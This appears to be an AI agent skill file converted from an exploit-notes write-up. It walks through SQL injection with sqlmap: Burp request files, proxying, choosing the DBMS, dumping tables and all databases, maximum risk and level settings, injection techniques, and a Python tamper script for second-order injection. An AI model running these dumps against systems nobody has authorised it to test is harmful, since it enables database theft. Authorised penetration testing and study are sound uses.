---
id: challenge-sql-injection-with-sqlmap-aafc30
name: sql injection with sqlmap
description: We can specify a request file which is downloaded from Burp Suite. In Burp Suite, right-click on the HTTP request header screen, then click Save Item to download the request file. We can use it with SQLmap. Add the "-r" flag as below. In addition, we can see payloads to be tested in Burp Suite by setting the Burp proxy IP address to the --proxy flag.
category: pwn
triggers: [sql injection with sqlmap, general, unknown, sql, injection, sqlmap]
tools: [burpsuite, sqlmap, curl, netcat, python, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-288d36643c4b
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sql injection with sqlmap

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-288d36643c4b.json` (`TECH-934E4C6D4F7E0398`)
**Source validation:** `imported`

## When to use

- sql injection with sqlmap
- general
- Unknown

## Steps

### 1. Using Burp Suite Request File

We can specify a request file which is downloaded from Burp Suite. In Burp Suite, right-click on the HTTP request header screen, then click Save Item to download the request file. We can use it with SQLmap. Add the "-r" flag as below. In addition, we can see payloads to be tested in Burp Suite by setting the Burp proxy IP address to the --proxy flag.

```bash
sqlmap -r request.txt
```

### 2. Using Burp Suite Request File (command 2)

We can specify a request file which is downloaded from Burp Suite. In Burp Suite, right-click on the HTTP request header screen, then click Save Item to download the request file. We can use it with SQLmap. Add the "-r" flag as below. In addition, we can see payloads to be tested in Burp Suite by setting the Burp proxy IP address to the --proxy flag.

```bash
# --proxy: Set proxy URL e.g. we can inspect requests in BurpSuite by port 8080 (default port for BurpSuite)
sqlmap -u "https://example.com/?q=test" --proxy http://127.0.0.1:8080
```

### 3. Specify DBMS (Database Management System)

We can specify DBMS such as mysql, postgres, sqlite to avoid unnecessary attempts.

```bash
sqlmap -u "https://example.com/?q=test" --dbms mysql
sqlmap -u "https://example.com/?q=test" --dbms postgres
sqlmap -u "https://example.com/?q=test" --dbms sqlite
```

### 4. Dump Entories

We can dump entories by adding --dump flag.

```bash
sqlmap -u "https://example.com/?q=test" --dump
# Specify dbms, database, table
sqlmap -u "https://example.com/?q=test" --dump --dbms mysql -D exampledb -T users

# Dump all entories
sqlmap -u "https://example.com/?q=test" --dump-all
```

### 5. Risk/Level

We can specify the injection risk and level. risk Risk of tests to perform. Default is 1. Max is 3. level Level of tests to perform. Default is 1. Max is 5.

```bash
sqlmap -u "https://example.com/?q=test" --dump --dbms mysql --risk 3 --level 5
```

### 6. Fresh Queries

If the database is modified, we can refresh the states by adding --fresh-queries.

```bash
# --fresh-queries: new data in tables
sqlmap -u "https://example.com/?q=test" --fresh-queries
```

### 7. Injection Techniques

We can specify the injection technique to test by adding --technique.

```bash
# Union attack (U)
sqlmap -u "https://example.com/?q=test" --technique U
# --delay 2: Time delay
sqlmap -u "https://example.com/?q=test" --technique U --delay 2

# Time-based Blind SQLi (T)
sqlmap -u "https://example.com/?q=test" --technique T

# Boolean-based blind injection (B)
sqlmap -u "https://example.com/?q=test" --technique B
```

### 8. Sleep

We can sleep for each injection.

```bash
# --time-sec 2: Sleep 2 seconds.
sqlmap -u "https://example.com/?q=test" --time-sec 2
```

### 9. Ignore HTTP response code

We can ignore specific HTTP response (status) code.

```bash
# Ignore 401 (Unauthorized)
sqlmap -u "https://example.com/?q=test" --ignore-code 401

# Ignore 500 (Internal Server Error)
sqlmap -u "https://example.com/?q=test" --ignore-code 500
```

### 10. Drop Set-Cookie

We can drop Set-Cookie from HTTP response headers.

```bash
sqlmap -u "https://example.com/?q=test" --drop-set-cookie
```

### 11. Method 1. Simply adding the second request

We can add second-url or second-req flag in sqlmap command. Note that each request file (e.g. req1.txt, req2.txt) is downloaded by clicking "save item" in each request in BurpSuite.

```bash
# -p: Specify the parameter where payload will be put
sqlmap -u "https://example.com/profile/change" -p email  --second-url "https://example.com/dashboard"
sqlmap -r req1.txt -p email --second-req req2.txt
```

### 12. Method 2. Tampering

If we could not achieve with the method 1, it’s worth to create a tamper function. For example, create tamper.py with the content below. By setting the proxy to http://127.0.0.1:8080, we can see the requests and the responses in BurpSuite. After creating, run sqlmap as below.

```python
#!/usr/bin/env python
import re
import requests
from lib.core.enums import PRIORITY
__priority__ = PRIORITY.NORMAL

def dependencies():
    pass

def change_profile(payload):
    proxies = {'http':'http://127.0.0.1:8080'}
    cookies = {"ExampleToken": "abcdef...xyz"}

    params = {"username":"tester", "email":payload}
    url = "https://example.com/profile/change"
    req = requests.post(url, data=params, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)
		# If we need to send json param, use `json` attribute instead of `data`.

    url = "https://example.com/dashboard"
    req = requests.get(url, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

def tamper(payload, **kwargs):
    headers = kwargs.get("headers", {})
    change_profile(payload)
    return payload
```

## Placeholders to review

`PRIORITY`, `NORMAL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
